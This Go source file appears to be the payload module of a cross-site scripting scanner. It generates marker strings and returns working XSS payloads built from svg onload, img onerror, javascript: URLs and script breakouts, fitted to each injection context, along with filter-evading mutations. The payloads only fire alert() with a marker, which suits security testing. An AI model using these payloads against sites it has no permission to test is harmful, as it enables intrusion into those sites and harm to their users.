package payload

import (
	"crypto/rand"
	"encoding/hex"
	"os"
	"strings"
)

func Marker() string {
	buffer := make([]byte, 5)
	if _, err := rand.Read(buffer); err != nil {
		return "spk00000000"
	}
	return "spk" + hex.EncodeToString(buffer)
}

func Probe(marker string) string {
	return marker + "<svg/>'\"=`" + marker
}

func Verifiers(context, mark string) []string {
	switch context {
	case "html":
		return []string{"<svg onload=alert(" + mark + ")>", "<img src=x onerror=alert(" + mark + ")>"}
	case "attr-double":
		return []string{"\"><svg onload=alert(" + mark + ")>", "\" onmouseover=alert(" + mark + ") x=\""}
	case "attr-single":
		return []string{"'><svg onload=alert(" + mark + ")>", "' onmouseover=alert(" + mark + ") x='"}
	case "attr-unquoted":
		return []string{" onmouseover=alert(" + mark + ") ", "><svg onload=alert(" + mark + ")>"}
	case "script":
		return []string{"</script><svg onload=alert(" + mark + ")>", "';alert(" + mark + ")//", "\";alert(" + mark + ")//"}
	case "url":
		return []string{"javascript:alert(" + mark + ")"}
	case "json":
		return []string{"</script><svg onload=alert(" + mark + ")>", "<svg onload=alert(" + mark + ")>"}
	case "comment":
		return []string{"--><svg onload=alert(" + mark + ")>"}
	default:
		return []string{"\"><svg onload=alert(" + mark + ")>", "'><svg onload=alert(" + mark + ")>", "<svg onload=alert(" + mark + ")>"}
	}
}

func Mutations(mark string) []string {
	return []string{
		"<sVg oNloAd=alert(" + mark + ")>",
		"<svg/onload=alert(" + mark + ")>",
		"<img src=x onerror=alert(" + mark + ")>",
		"<details open ontoggle=alert(" + mark + ")>",
		"<input autofocus onfocus=alert(" + mark + ")>",
		"<svg><animate onbegin=alert(" + mark + ") attributeName=x dur=1s>",
	}
}

func Load(path string) ([]string, error) {
	data, err := os.ReadFile(path)
	if err != nil {
		return nil, err
	}
	var out []string
	for _, line := range strings.Split(string(data), "\n") {
		line = strings.TrimSpace(line)
		if line != "" && !strings.HasPrefix(line, "#") {
			out = append(out, line)
		}
	}
	return out, nil
}
